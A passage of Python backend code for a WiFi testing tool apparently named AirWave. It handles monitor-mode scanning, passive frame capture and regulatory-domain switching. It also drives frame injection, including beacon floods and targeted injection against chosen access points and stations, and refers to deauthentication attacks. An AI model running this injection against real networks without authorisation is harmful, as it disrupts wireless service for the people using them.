    except Exception:
        pass
    return mon


def stop_background_scan(wait_timeout: float = 5.0):
    """攻击前必须独占 monitor：停掉后台连续扫描，否则两个 airodump 会互相抢频道/抢网卡。"""
    global scan_stop_flag
    scan_stop_flag = True
    subprocess.run(["sudo", "pkill", "-f", "airodump-ng"], capture_output=True)
    start = time.time()
    while time.time() - start < wait_timeout:
        r = subprocess.run(["pgrep", "-f", "airodump-ng"], capture_output=True, text=True)
        if not r.stdout.strip():
            break
        time.sleep(0.5)
    with state_lock:
        if scan_state.get("status") in ("scanning", "continuous"):
            scan_state["status"] = "stopped"


def run_active_probe(ssids: List[str], dwell: float = 0.45):
    """后台执行主动 Probe：逐信道发 Probe Request，回收 Probe Response。

    主进程不以 root 运行，所以真正的 raw socket 注入交给 active_probe.py，
    通过 sudo -n 调用；结果以一行 JSON 回传。
    """
    global probe_state
    started = time.time()
    try:
        config = load_config()
        mon = ensure_monitor(config)
        if not os.path.exists(f"/sys/class/net/{mon}"):
            raise RuntimeError(f"monitor 接口 {mon} 不存在，请先用启动向导创建")
        with state_lock:
            probe_state["status"] = "running"
        helper = str(BASE_DIR / "active_probe.py")
        if not os.path.exists(helper):
            raise RuntimeError("缺少 active_probe.py，请先同步后端文件")
        cmd = ["sudo", "-n", "python3", helper, "--iface", mon,
               "--dwell", str(max(0.2, min(1.5, float(dwell)))),
               "--rounds", "4"]
        for s in ssids[:8]:
            cmd += ["--ssid", s]
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=150)
        payload = None
        for line in reversed((r.stdout or "").splitlines()):
            line = line.strip()
            if line.startswith("{"):
                try:
                    payload = json.loads(line)
                    break
                except Exception:
                    continue
        if not payload:
            detail = (r.stderr or r.stdout or "主动 Probe 没有返回结果").strip()
            raise RuntimeError(detail[:300])
        payload["status"] = "done" if payload.get("ok") else "error"
        payload["finished_at"] = time.time()
        payload["elapsed"] = round(payload["finished_at"] - started, 1)
        with state_lock:
            probe_state = payload
    except Exception as e:
        with state_lock:
            probe_state = {"status": "error", "started_at": started, "finished_at": time.time(),
                           "elapsed": round(time.time() - started, 1), "targets": ssids,
                           "channels": [], "dfs": [], "responses": [], "sent": 0,
                           "error": str(e)[:300]}


def run_phy_width_test(channel: int, frames: int):
    """F05/F06：切换 HT/VHT 带宽并发固定帧数，记录实际 width/center 与 pps。"""
    global phy_state
    started = time.time()
    progress_path = str(BASE_DIR / "phy_test_progress.json")
    try:
        config = load_config()
        mon = ensure_monitor(config)
        if not os.path.exists(f"/sys/class/net/{mon}"):
            raise RuntimeError(f"monitor 接口 {mon} 不存在，请先用启动向导创建")
        helper = str(BASE_DIR / "phy_width_test.py")
        if not os.path.exists(helper):
            raise RuntimeError("缺少 phy_width_test.py，请先同步后端文件")
        with state_lock:
            phy_state = {"status": "running", "started_at": started, "finished_at": None,
                         "channel": channel, "frames": frames, "results": [],
                         "current": "", "error": "", "progress_path": progress_path}
        cmd = ["sudo", "-n", "python3", helper, "--iface", mon,
               "--channel", str(channel), "--frames", str(frames),
               "--progress", progress_path]
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
        payload = None
        for line in reversed((r.stdout or "").splitlines()):
            line = line.strip()
            if line.startswith("{"):
                try:
                    payload = json.loads(line)
                    if "results" in payload:
                        break
                except Exception:
                    continue
        if not payload:
            detail = (r.stderr or r.stdout or "PHY 测试没有返回结果").strip()
            raise RuntimeError(detail[:300])
        payload["status"] = "done" if payload.get("ok") else "mismatch"
        payload["finished_at"] = time.time()
        payload["elapsed"] = round(payload["finished_at"] - started, 1)
        payload["channel"] = channel
        payload["frames"] = frames
        with state_lock:
            phy_state = payload
    except Exception as e:
        with state_lock:
            phy_state = {"status": "error", "started_at": started, "finished_at": time.time(),
                         "elapsed": round(time.time() - started, 1),
                         "channel": channel, "frames": frames, "results": [],
                         "current": "", "error": str(e)[:300], "progress_path": progress_path}


def new_scan_id() -> str:
    return time.strftime("%Y%m%d_%H%M%S") + "_" + uuid.uuid4().hex[:6]


# ---- 实验室：无凭据帧被动观测 ----
LAB_FRAME_NAMES = {
    (0, 0): "Association Request", (0, 1): "Association Response",
    (0, 2): "Reassociation Request", (0, 3): "Reassociation Response",
    (0, 4): "Probe Request", (0, 5): "Probe Response",
    (0, 8): "Beacon", (0, 9): "ATIM", (0, 10): "Disassociation",
    (0, 11): "Authentication", (0, 12): "Deauthentication",
    (0, 13): "Action",
    (1, 2): "Trigger", (1, 3): "Tack", (1, 4): "Beamforming Report Poll",
    (1, 5): "VHT NDP Announcement", (1, 6): "Control Wrapper",
    (1, 7): "Reserved Control", (1, 8): "BAR", (1, 9): "BA", (1, 10): "PS-Poll",
    (1, 11): "RTS", (1, 12): "CTS", (1, 13): "ACK",
    (1, 14): "CF-End", (1, 15): "CF-End + CF-ACK",
    (2, 0): "Data", (2, 1): "Data + CF-ACK", (2, 2): "Data + CF-Poll",
    (2, 3): "Data + CF-ACK + CF-Poll", (2, 4): "Null", (2, 5): "CF-ACK",
    (2, 6): "CF-Poll", (2, 7): "CF-ACK + CF-Poll", (2, 8): "QoS Data",
    (2, 9): "QoS Data + CF-ACK", (2, 10): "QoS Data + CF-Poll",
    (2, 11): "QoS Data + CF-ACK + CF-Poll", (2, 12): "QoS Null",
    (2, 13): "QoS CF-Poll", (2, 14): "QoS CF-ACK + CF-Poll",
    (2, 15): "QoS CF-ACK",
}


def _lab_parse_cap(cap: str) -> dict:
    """解析实验室 pcap；运行中也会被调用，用来做实时帧计数。"""
    if not cap or not os.path.exists(cap):
        return {}
    try:
        r = subprocess.run(
            ["tshark", "-r", cap, "-T", "fields",
             "-e", "wlan.fc.type", "-e", "wlan.fc.subtype",
             "-e", "wlan.sa", "-e", "wlan.da", "-e", "wlan.bssid"],
            capture_output=True, text=True, timeout=30,
        )
    except Exception:
        return {}
    counts = {}
    type_counts = {0: 0, 1: 0, 2: 0}
    events = []
    total = 0
    for line in (r.stdout or "").splitlines():
        cols = line.split("\t")
        if len(cols) < 5:
            continue
        try:
            ftype, subtype = int(cols[0]), int(cols[1])
        except Exception:
            continue
        total += 1
        type_counts[ftype] = type_counts.get(ftype, 0) + 1
        key = (ftype, subtype)
        name = LAB_FRAME_NAMES.get(key, f"type={ftype} subtype={subtype}")
        counts[name] = counts.get(name, 0) + 1
        if ftype == 0 and subtype in (10, 12, 13):
            events.append({"frame": name, "sa": (cols[2] or "").lower(),
                           "da": (cols[3] or "").lower(), "bssid": (cols[4] or "").lower()})
    frames = [{"frame": k, "count": v} for k, v in sorted(counts.items(), key=lambda x: -x[1])]
    return {"frames": frames, "events": events[-80:],
            "summary": {"total": total,
                        "management": type_counts.get(0, 0),
                        "control": type_counts.get(1, 0),
                        "data": type_counts.get(2, 0),
                        "deauth": counts.get("Deauthentication", 0),
                        "disassoc": counts.get("Disassociation", 0),
                        "action": counts.get("Action", 0),
                        "beacon": counts.get("Beacon", 0),
                        "probe_response": counts.get("Probe Response", 0),
                        "rts": counts.get("RTS", 0), "cts": counts.get("CTS", 0),
                        "ack": counts.get("ACK", 0), "bar": counts.get("BAR", 0),
                        "ba": counts.get("BA", 0), "ps_poll": counts.get("PS-Poll", 0)}}


def run_lab_detect(bssid: str, channel: int, seconds: int):
    """被动模式：只在目标信道抓帧，不做任何注入；运行中每秒刷新计数。"""
    global lab_state
    started = time.time()
    cap_prefix = f"/tmp/airwave_lab_{int(started)}_{uuid.uuid4().hex[:6]}"
    cap = f"{cap_prefix}-01.cap"
    try:
        cfg = load_config()
        mon = ensure_monitor(cfg)
        if not os.path.exists(f"/sys/class/net/{mon}"):
            raise RuntimeError(f"monitor 接口 {mon} 不存在")
        with state_lock:
            lab_state = {"status": "running", "mode": "passive", "phase": "starting",
                         "started_at": started, "finished_at": None,
                         "target": {"bssid": bssid, "channel": channel},
                         "seconds": seconds, "frames": [], "events": [], "summary": {},
                         "sent": 0, "tx_log": [], "responses": [],
                         "iface": mon, "progress": 0,
                         "elapsed": 0, "remaining": seconds, "error": ""}
        cmd = ["sudo", "airodump-ng", mon, "-c", str(channel)]
        if bssid:
            cmd += ["--bssid", bssid]
        cmd += ["--output-format", "pcap", "-w", cap_prefix]
        proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        with state_lock:
            lab_state["phase"] = "capturing"
        deadline = started + max(5, min(60, int(seconds)))
        last_size = -1
        try:
            while time.time() < deadline and not lab_cancel_event.is_set():
                time.sleep(max(0.2, min(1.0, deadline - time.time())))
                if not os.path.exists(cap):
                    continue
                try:
                    size = os.path.getsize(cap)
                except Exception:
                    size = -1
                if size > 0 and size != last_size:
                    last_size = size
                    parsed = _lab_parse_cap(cap)
                    if parsed:
                        with state_lock:
                            lab_state.update({
                                "frames": parsed["frames"],
                                "events": parsed["events"],
                                "summary": parsed["summary"],
                                "phase": "capturing",
                                "elapsed": round(time.time() - started, 1),
                                "remaining": max(0, round(deadline - time.time(), 1)),
                                "progress": min(99, int((time.time() - started) / max(1, seconds) * 100)),
                            })
        finally:
            proc.terminate()
            try:
                proc.wait(timeout=4)
            except Exception:
                proc.kill()
        if lab_cancel_event.is_set():
            with state_lock:
                lab_state.update({
                    "status": "done", "phase": "stopped", "finished_at": time.time(),
                    "elapsed": round(time.time() - started, 1),
                    "remaining": 0, "progress": 100, "stopped": True,
                })
            return
        parsed = _lab_parse_cap(cap)
        if not parsed:
            raise RuntimeError("没有生成可解析的抓包文件，目标信道可能没有流量")
        with state_lock:
            lab_state.update({
                "status": "done", "phase": "done", "finished_at": time.time(),
                "frames": parsed["frames"], "events": parsed["events"],
                "summary": parsed["summary"], "progress": 100,
                "seconds": seconds, "elapsed": round(time.time() - started, 1),
                "remaining": 0,
            })
    except Exception as e:
        with state_lock:
            lab_state = {"status": "error", "mode": "passive", "phase": "error",
                         "started_at": started, "finished_at": time.time(),
                         "target": {"bssid": bssid, "channel": channel}, "seconds": seconds,
                         "frames": [], "events": [], "summary": {}, "sent": 0,
                         "tx_log": [], "responses": [], "error": str(e)[:300],
                         "progress": 0, "elapsed": round(time.time() - started, 1), "remaining": 0}
    finally:
        try:
            subprocess.run(["sudo", "bash", "-c", f"rm -f {cap_prefix}-*"], capture_output=True, timeout=5)
        except Exception:
            pass


def run_lab_active(bssid: str, channel: int, seconds: int, essid: str,
                   frame: str = "probe", sta: str = "", extra: dict = None):
    """主动模式：按选择的帧类型发送；每次发送计数写回 UI。

    Probe 仍走 active_probe.py（会回收 Probe Response）；其余帧走
    lab_inject.py。helper 都是 sudo 调用，主进程只负责进度和展示。
    """
    global lab_state, scan_state, lab_active_proc
    extra = extra or {}
    started = time.time()
    frame = (frame or "probe").strip().lower()
    progress_path = f"/tmp/airwave_lab_active_{int(started)}_{uuid.uuid4().hex[:6]}.json"
    try:
        cfg = load_config()
        mon = ensure_monitor(cfg)
        if not os.path.exists(f"/sys/class/net/{mon}"):
            raise RuntimeError(f"monitor 接口 {mon} 不存在")
        with state_lock:
            lab_state = {"status": "running", "mode": "active", "phase": "starting",
                         "started_at": started, "finished_at": None,
                         "target": {"bssid": bssid, "channel": channel, "essid": essid,
                                    "frame": frame, "sta": sta,
                                    "ssids": extra.get("ssids", ""),
                                    "rate": extra.get("rate", 100),
                                    "engine": extra.get("engine", "scapy")},
                         "seconds": seconds, "frames": [], "events": [], "summary": {},
                         "sent": 0, "tx_log": [], "responses": [], "iface": mon,
                         "fps": None, "ssid_rate": None, "ssid_interval": None,
                         "progress": 0, "elapsed": 0, "remaining": seconds,
                         "error": "", "send_errors": [], "frame": frame, "sta": sta}
        if frame == "probe":
            helper = str(BASE_DIR / "active_probe.py")
            if not os.path.exists(helper):
                raise RuntimeError("缺少 active_probe.py，请先同步后端文件")
            # 一轮约 0.9 秒（0.45 秒发送 + 0.45 秒回收）；按用户时长铺满，
            # 不再用 60 轮封顶，否则长任务会提前结束。
            rounds = max(4, min(4000, int(seconds / 0.9)))
            cmd = ["sudo", "-n", "python3", helper, "--iface", mon,
                   "--channel", str(channel), "--dwell", "0.45",
                   "--rounds", str(rounds), "--progress-file", progress_path]
            if bssid:
                cmd += ["--bssid", bssid]
            if essid:
                cmd += ["--ssid", essid]
            phase_name = "probing"
        elif frame == "beacon_flood":
            helper = str(BASE_DIR / "lab_inject.py")
            if not os.path.exists(helper):
                raise RuntimeError("缺少 lab_inject.py，请先同步后端文件")
            rate = max(10, min(1000, int(extra.get("rate") or 100)))
            cmd = ["sudo", "-n", "python3", helper, "--iface", mon,
                   "--channel", str(channel), "--frame", frame,
                   "--seconds", str(seconds),
                   "--count", str(min(60000, max(20, seconds * rate))),
                   "--rate", str(rate),
                   "--ssids", str(extra.get("ssids") or essid or "AirWave-Lab"),
                   "--random-bssid", "1" if extra.get("random_bssid", True) else "0",
                   "--engine", str(extra.get("engine") or "scapy"),
                   "--progress-file", progress_path]
            if not extra.get("random_bssid", True):
                cmd += ["--bssid", bssid or "02:00:00:00:00:01"]
            phase_name = "flooding"
        else:
            helper = str(BASE_DIR / "lab_inject.py")
            if not os.path.exists(helper):
                raise RuntimeError("缺少 lab_inject.py，请先同步后端文件")
            cmd = ["sudo", "-n", "python3", helper, "--iface", mon,
                   "--channel", str(channel), "--frame", frame,
                   "--seconds", str(seconds), "--count", str(1000000 if frame == "beacon_flood" else max(20, seconds * 20)),
                   "--progress-file", progress_path]
            if bssid:
                cmd += ["--bssid", bssid]
            if essid:
                cmd += ["--ssid", essid]
            if sta:
                cmd += ["--sta", sta]
            phase_name = "injecting"
        with state_lock:
            lab_state["phase"] = phase_name
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                                text=True, bufsize=1)
        lab_active_proc = proc
        deadline = started + seconds + 35
        while (proc.poll() is None and time.time() < deadline
               and not lab_cancel_event.is_set()):
            if os.path.exists(progress_path):
                try:
                    with open(progress_path, "r", encoding="utf-8") as f:
                        p = json.load(f)
                except Exception:
                    p = None
                if p:
                    p_sent = int(p.get("sent") or 0)
                    p_elapsed = max(0.1, time.time() - started)
                    p_fps = round(p_sent / p_elapsed, 1)
                    p_ssids = int(p.get("unique_ssids") or 0)
                    p_ssid_rate = round(min(p_fps, p_ssids), 1) if p_ssids else 0
                    p_ssid_interval = round(p_ssids / p_fps, 2) if (p_ssids and p_fps > 0) else None
                    with state_lock:
                        lab_state.update({
                            "sent": p_sent,
                            "tx_log": p.get("tx_log") or [],
                            "responses": p.get("responses") or [],
                            "send_errors": p.get("send_errors") or [],
                            # 以主进程的墙钟时间重算，避免 mdk4 停止刷新 stdout 后
                            # 进度文件里的 fps 变成过期值。
                            "fps": p_fps,
                            "ssid_rate": p_ssid_rate,
                            "ssid_interval": p_ssid_interval,
                            "unique_bssids": p.get("unique_bssids"),
                            "unique_ssids": p.get("unique_ssids"),
                            "sample_aps": p.get("sample_aps") or [],
                            "engine": p.get("engine"),
                            "phase": phase_name,
                            "elapsed": round(time.time() - started, 1),
                            "remaining": max(0, round(seconds - (time.time() - started), 1)),
                            "progress": min(99, int((time.time() - started) / max(1, seconds) * 100)),
                        })
            time.sleep(0.4)
        stopped = lab_cancel_event.is_set()
        if proc.poll() is None:
            proc.terminate()
            try:
                proc.wait(timeout=5)
            except Exception:
                proc.kill()
        out, err = proc.communicate(timeout=5)
        payload = None
        for line in reversed((out or "").splitlines()):
            line = line.strip()
            if line.startswith("{"):
                try:
                    payload = json.loads(line)
                    break
                except Exception:
                    continue
        if not payload and stopped:
            # 用户主动停止：保留已发送计数，不让 helper 的缺失结果覆盖成 error。
            with state_lock:
                snap = dict(lab_state)
            payload = {"ok": True, "stopped": True,
                       "sent": int(snap.get("sent") or 0),
                       "unique_ssids": snap.get("unique_ssids"),
                       "unique_bssids": snap.get("unique_bssids"),
                       "fps": snap.get("fps"),
                       "ssid_rate": snap.get("ssid_rate"),
                       "ssid_interval": snap.get("ssid_interval"),
                       "sample_aps": snap.get("sample_aps") or [],
                       "tx_log": snap.get("tx_log") or [],
                       "responses": snap.get("responses") or [],
                       "send_errors": snap.get("send_errors") or [],
                       "engine": snap.get("engine")}
        if not payload:
            raise RuntimeError((err or out or "主动模式没有返回结果").strip()[:300])
        payload["status"] = "done" if payload.get("ok") else "error"
        payload["mode"] = "active"
        payload["phase"] = "done" if payload.get("ok") else "error"
        payload["frame"] = frame
        payload["sta"] = sta
        payload["target"] = {"bssid": bssid, "channel": channel, "essid": essid,
                             "frame": frame, "sta": sta,
                             "ssids": extra.get("ssids", ""),
                             "rate": extra.get("rate", 100),
                             "engine": extra.get("engine", "scapy")}
        payload["seconds"] = seconds
        final_elapsed = max(0.1, time.time() - started)
        live_fps = round(int(payload.get("sent") or 0) / final_elapsed, 1)
        live_ssids = int(payload.get("unique_ssids") or 0)
        payload["ssid_rate"] = round(min(live_fps, live_ssids), 1) if live_ssids else 0
        payload["ssid_interval"] = round(live_ssids / live_fps, 2) if (live_ssids and live_fps > 0) else None
        payload["summary"] = {"sent": int(payload.get("sent") or 0),
                              "responses": len(payload.get("responses") or []),
                              "errors": len(payload.get("send_errors") or []),
                              "unique_bssids": payload.get("unique_bssids"),
                              "unique_ssids": payload.get("unique_ssids"),
                              "sample_aps": len(payload.get("sample_aps") or []),
                              "fps": payload.get("fps"),
                              "ssid_rate": payload.get("ssid_rate"),
                              "ssid_interval": payload.get("ssid_interval"),
                              "frame": payload.get("frame_label") or frame}
        payload["finished_at"] = time.time()
        payload["elapsed"] = round(time.time() - started, 1)
        payload["progress"] = 100 if payload.get("ok") else 0
        payload["remaining"] = 0
        # Beacon Flood 的已发送 SSID/BSSID 样本同步到扫描页，避免用户注入完
        # 再打开扫描页时只看到空列表；这些记录标记为 lab_flood，不会被当成真实扫描。
        if frame == "beacon_flood" and payload.get("ok"):
            now_ts = time.strftime("%Y-%m-%d %H:%M:%S")
            flood_aps = []
            for ap in (payload.get("sample_aps") or []):
                ssid = str(ap.get("ssid") or "")
                bssid = str(ap.get("bssid") or "")
                if not ssid or not bssid:
                    continue
                flood_aps.append({
                    "bssid": bssid, "essid": ssid,
                    "channel": int(ap.get("channel") or channel or 0),
                    "power": -30, "last_rssi": -30, "best_rssi": -30,
                    "privacy": "OPN", "protocol": "802.11", "pmf": "unknown",
                    "client_count": 0, "clients": [], "wps": False,
                    "first_seen": now_ts, "last_seen": now_ts,
                    "source": "lab_flood",
                })
            if flood_aps:
                with state_lock:
                    if scan_state.get("status") not in ("scanning", "continuous"):
                        scan_state = {
                            "status": "done", "aps": flood_aps,
                            "unassociated": [], "scan_id": "LAB-FLOOD",
                            "source": "lab_flood", "lab_flood": True,
                            "started_at_ts": started, "finished_at_ts": time.time(),
                            "band": "lab", "band_label": "LAB FLOOD",
                            "band_channels": "CH %s" % channel,
                            "error": "",
                        }
        with state_lock:
            lab_state = payload
        lab_active_proc = None
    except Exception as e:
        with state_lock:
            lab_state = {"status": "error", "mode": "active", "phase": "error",
                         "started_at": started, "finished_at": time.time(),
                         "target": {"bssid": bssid, "channel": channel, "essid": essid,
                                    "frame": frame, "sta": sta},
                         "seconds": seconds, "frames": [], "events": [], "summary": {},
                         "sent": 0, "tx_log": [], "responses": [], "send_errors": [],
                         "error": str(e)[:300], "progress": 0,
                         "elapsed": round(time.time() - started, 1), "remaining": 0,
                         "frame": frame, "sta": sta}
    finally:
        try:
            os.remove(progress_path)
        except Exception:
            pass


def _scan_file_paths(scan_id: str):
    return (SCANS_DIR / f"scan_{scan_id}.live.json", SCANS_DIR / f"scan_{scan_id}.json")


def write_scan_snapshot(path: Path, scan_id: str, status: str, started_at: float,
                        aps: list, unassociated: list, station_count: int,
                        continuous: bool, ended_at: float = None,
                        error: str = ""):
    """原子写入扫描快照。自动保存和最终保存共用同一份结构。"""
    now = time.time()
    started_str = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(started_at))
    ended_str = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(ended_at)) if ended_at else ""
    active_location, _, _ = gps_service.effective_scan_location()
    payload = {
        "scan_id": scan_id,
        "status": status,
        "continuous": bool(continuous),
        "timestamp": ended_str or time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(now)),
        "started_at": started_str,
        "ended_at": ended_str,
        "last_saved_at": time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(now)),
        "duration": max(0, int(now - started_at)),
        "ap_count": len(aps),
        "station_count": int(station_count or 0),
        "location": active_location,
        "aps": aps,
        "unassociated": unassociated,
    }
    if error:
        payload["error"] = error
    path.parent.mkdir(parents=True, exist_ok=True)
    tmp = path.with_name(path.name + ".tmp")
    with open(tmp, "w", encoding="utf-8") as f:
        json.dump(payload, f, ensure_ascii=False, indent=2)
    os.replace(tmp, path)


def local_wifi_macs(exclude_prefix: str = ""):
    """本机自己的 WiFi MAC（含上网用的 wlan0），攻击时排除，避免把自己踢下线。"""
    macs = set()
    try:
        for name in os.listdir("/sys/class/net"):
            if exclude_prefix and name.startswith(exclude_prefix):
                continue
            base = f"/sys/class/net/{name}"
            if not os.path.exists(f"{base}/wireless"):
                continue
            try:
                with open(f"{base}/address") as f:
                    macs.add(f.read().strip().lower())
            except Exception:
                pass
    except Exception:
        pass
    return macs


REG_COUNTRIES = ("US", "CN")


def _regdomain_from_channels(text: str) -> str:
    """country 98 是内核的交叉/自定义域；用实际信道表判断它更像 US 还是 CN。"""
    t = (text or "").replace("–", "-").replace("—", "-")
    has_100_144 = bool(re.search(r"5470\s*-\s*5730", t))
    has_cn_24 = bool(re.search(r"2400\s*-\s*2472", t))
    if has_100_144:
        return "US"
    # CN 的 5G 在 5725–5850，部分驱动会拆成 5725–5730 + 5730–5850；
    # 只要 2.4G 是 2400–2472 且没有 5470–5730，就按 CN 处理。
    if has_cn_24:
        return "CN"
    return ""


def get_regdomain() -> str:
    """读取当前 global regulatory country；失败时返回空字符串。"""
    try:
        r = subprocess.run(["iw", "reg", "get"], capture_output=True, text=True, timeout=6)
        if r.returncode != 0:
            return ""
        m = re.search(r"^country\s+([A-Z0-9]{2})", r.stdout, re.MULTILINE)
        code = m.group(1).upper() if m else ""
        if code in REG_COUNTRIES:
            return code
        # 98 是内核 WORLD 域，不等于 CN；不能按信道表猜成 CN，
        # 否则接口会谎报“已切换 CN”，实际 iw phy 仍然禁用 12–14。
        if code == "98":
            return "98"
        return code
    except Exception:
        return ""


def get_radar_status() -> dict:
    """读取 monitor 当前信道和 wiphy 的 radar detection 标记，并回看内核雷达事件。"""
    result = {"ok": False, "monitor": "", "phy": "", "current_channel": None,
              "current_is_dfs": False, "supported": False, "channels": [],
              "count": 0, "events": [], "triggered": False, "error": "",
              "checked_at": time.time()}
    try:
        cfg = load_config()
        mon = ensure_monitor(cfg)
        result["monitor"] = mon
        if not os.path.exists(f"/sys/class/net/{mon}"):
            result["error"] = f"monitor 接口 {mon} 不存在"
            return result
        r = subprocess.run(["iw", "dev", mon, "info"], capture_output=True, text=True, timeout=8)
        if r.returncode != 0:
            result["error"] = (r.stderr or "iw dev info 失败").strip()[:200]
            return result
        m = re.search(r"wiphy\s+(\d+)", r.stdout)
        if not m:
            result["error"] = "无法解析 wiphy"
            return result
        phy = f"phy{m.group(1)}"
        result["phy"] = phy
        m = re.search(r"channel\s+(\d+)\s+\(([0-9.]+)\s+MHz\)", r.stdout)
        if m:
            result["current_channel"] = int(m.group(1))
        r = subprocess.run(["iw", "phy", phy, "info"], capture_output=True, text=True, timeout=10)
        if r.returncode != 0:
            result["error"] = (r.stderr or "iw phy info 失败").strip()[:200]
            return result
        channels = []
        for line in (r.stdout or "").splitlines():
            cm = re.search(r"\*\s+([0-9.]+)\s+MHz\s+\[(\d+)\].*radar detection", line)
            if cm:
                channels.append(int(cm.group(2)))
        result["channels"] = sorted(set(channels))
        result["count"] = len(result["channels"])
        result["supported"] = bool(result["channels"])
        result["current_is_dfs"] = result["current_channel"] in result["channels"]
        # dmesg 只在真的有 radar 事件时返回；避免 DFS/CAC 子串误匹配 systemd 日志
        try:
            d = subprocess.run(["sudo", "-n", "dmesg"], capture_output=True, text=True, timeout=8)
            events = []
            for line in (d.stdout or "").splitlines():
                if "radar" in line.lower():
                    events.append(line.strip()[:240])
            result["events"] = events[-10:]
            result["triggered"] = bool(result["events"])
        except Exception:
            pass
        result["ok"] = True
    except Exception as e:
        result["error"] = str(e)[:200]
    return result


def _wpa_country_hint(country: str) -> None:
    """iw reg set 从交叉域切回 US 时可能无效；用 wpa_supplicant 的 country 提示兜底。"""
    iface = os.environ.get("AIRWAVE_STA_IFACE", "wlan0")
    try:
        subprocess.run(["sudo", "wpa_cli", "-i", iface, "set", "country", country],
                       capture_output=True, text=True, timeout=8)
        subprocess.run(["sudo", "wpa_cli", "-i", iface, "reassociate"],
                       capture_output=True, text=True, timeout=8)
    except Exception:
        pass


def _wait_regdomain(expected: str, timeout: float = 2.5) -> str:
    """iw reg set 是异步生效；最多等 2.5 秒再读最终值。"""
    deadline = time.monotonic() + timeout
    actual = get_regdomain()
    while actual != expected and time.monotonic() < deadline:
        time.sleep(0.2)
        actual = get_regdomain()
    return actual


def set_regdomain(country: str) -> dict:
    """切换 global regulatory；只允许 US/CN，返回实际生效值。"""
    country = (country or "").strip().upper()
    if country not in REG_COUNTRIES:
        return {"ok": False, "requested": country, "country": get_regdomain(),
                "error": "只支持 US / CN"}
    try:
        r = subprocess.run(["sudo", "iw", "reg", "set", country],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return {"ok": False, "requested": country, "country": get_regdomain(),
                "error": f"执行 iw reg set 失败: {e}"}
    actual = _wait_regdomain(country, timeout=1.2)
    if actual != country:
        _wpa_country_hint(country)
        actual = _wait_regdomain(country, timeout=2.5)
    err = (r.stderr or "").strip()
    ok = actual == country
    if not ok and country == "CN" and actual in ("US", "98"):
        err = (f"当前 wlan0 关联的 AP Country IE / 内核域强制为 {actual}；"
               f"CN 需要断开 wlan0 或使用广播 Country IE=CN 的 AP")
    return {"ok": ok, "requested": country, "country": actual,
            "bands": regdomain_band_hint(actual),
            "error": "" if ok else (err or f"iw reg set 未生效，当前仍为 {actual or '未知'}")}


def regdomain_band_hint(country: str) -> dict:
    """按 regulatory 给出扫描页的频段范围文案。"""
    c = (country or "").upper()
    if c == "CN":
        return {"bg": "CH 1-13", "a": "CH 36-48 / 52-64 DFS / 149-165"}
    if c == "US":
        return {"bg": "CH 1-11", "a": "CH 36-48 / 52-64 DFS / 100-144 DFS / 149-165"}
    if c in ("98", "00", ""):
        # 内核 WORLD 域；不同驱动会禁用 12–14，按保守可用范围显示。
        return {"bg": "CH 1-11", "a": "CH 36-48 / 149-165"}
    return {"bg": "CH 1-14", "a": "CH 36-177"}


def run_scan(duration: int = 20, continuous: bool = False, seed_aps=None, seed_unassoc=None,
             scan_id: str = None):
    global scan_state, scan_stop_flag
    scan_stop_flag = False
    _wps_cache.clear()
    seed = [dict(a) for a in (seed_aps or []) if isinstance(a, dict) and a.get("bssid")]
    seed_un = [dict(s) for s in (seed_unassoc or []) if isinstance(s, dict) and s.get("mac")]
    scan_id = scan_id or new_scan_id()
    start_time = time.time()
    live_file, final_file = _scan_file_paths(scan_id)
    reg_country = get_regdomain()
    with state_lock:
        scan_state = {"status": "scanning", "aps": seed, "unassociated": seed_un,
                      "started_at": start_time, "duration": duration, "source": "live",
                      "continuous": continuous, "scan_id": scan_id,
                      "scan_file": final_file.name, "live_file": live_file.name,
                      "last_autosave_at": "", "band": "", "band_label": "SCAN STARTING",
                      "band_channels": "", "band_started_at": 0, "band_duration": 0,
                      "band_step": 0, "regdomain": reg_country}
    # 先落一个 0 秒快照：即使进程随后被 kill，也能从历史里找回这次扫描
    try:
        write_scan_snapshot(live_file, scan_id, "running", start_time, seed, seed_un,
                            len(seed) + len(seed_un), continuous)
    except Exception:
        pass
    last_autosave = [time.time()]

    try:
        # 攻击进行中不允许同时扫描：同一块 monitor 上两个 airodump 会互相抢频道
        with state_lock:
            _st = attack_state.get("status", "")
            if _st in ACTIVE_ATTACK_STATES or _st.startswith("deauth_round_"):
                msg = "攻击进行中，请等攻击结束后再扫描（同一网卡不能同时抓包）"
                scan_state = {"status": "error", "aps": [], "unassociated": [],
                              "error": msg, "started_at": start_time, "duration": 0,
                              "scan_id": scan_id, "scan_file": final_file.name,
                              "continuous": continuous}
                try:
                    write_scan_snapshot(live_file, scan_id, "error", start_time, seed, seed_un,
                                        len(seed) + len(seed_un), continuous,
                                        ended_at=time.time(), error=msg)
                except Exception:
                    pass
                return
        subprocess.run(["sudo", "pkill", "-f", "airodump-ng"], capture_output=True)
        time.sleep(2)

        tmp_prefix = "/tmp/wifiscan_tool"
        # 清掉上一轮的 -01/-02/... 残留，否则 airodump 会新建 -02，wash 找错文件
        subprocess.run(["sudo", "bash", "-c", "rm -f /tmp/wifiscan_tool-*"], capture_output=True)

        config = load_config()
        mon = ensure_monitor(config)
        if not os.path.exists(f"/sys/class/net/{mon}"):
            msg = f"monitor 接口 {mon} 不存在，请先用启动向导创建"
            with state_lock:
                scan_state = {"status": "error", "aps": [], "unassociated": [],
                              "error": msg, "started_at": start_time, "duration": 0,
                              "scan_id": scan_id, "scan_file": final_file.name,
                              "continuous": continuous}
            try:
                write_scan_snapshot(live_file, scan_id, "error", start_time, seed, seed_un,
                                    len(seed) + len(seed_un), continuous,
                                    ended_at=time.time(), error=msg)
            except Exception:
                pass
            return

        # 每次扫描开始前把页面选中的 regulatory 再钉一次；AP 的 Country IE
        # 可能在重连后把 global 改回去，这里保证本轮按用户选择的 US/CN 起跳。
        if reg_country in REG_COUNTRIES:
            subprocess.run(["sudo", "iw", "reg", "set", reg_country], capture_output=True)

        # 分两遍扫：先 2.4G 再 5G。单遍 ab 全频跳频道时每个信道只停留零点几秒，
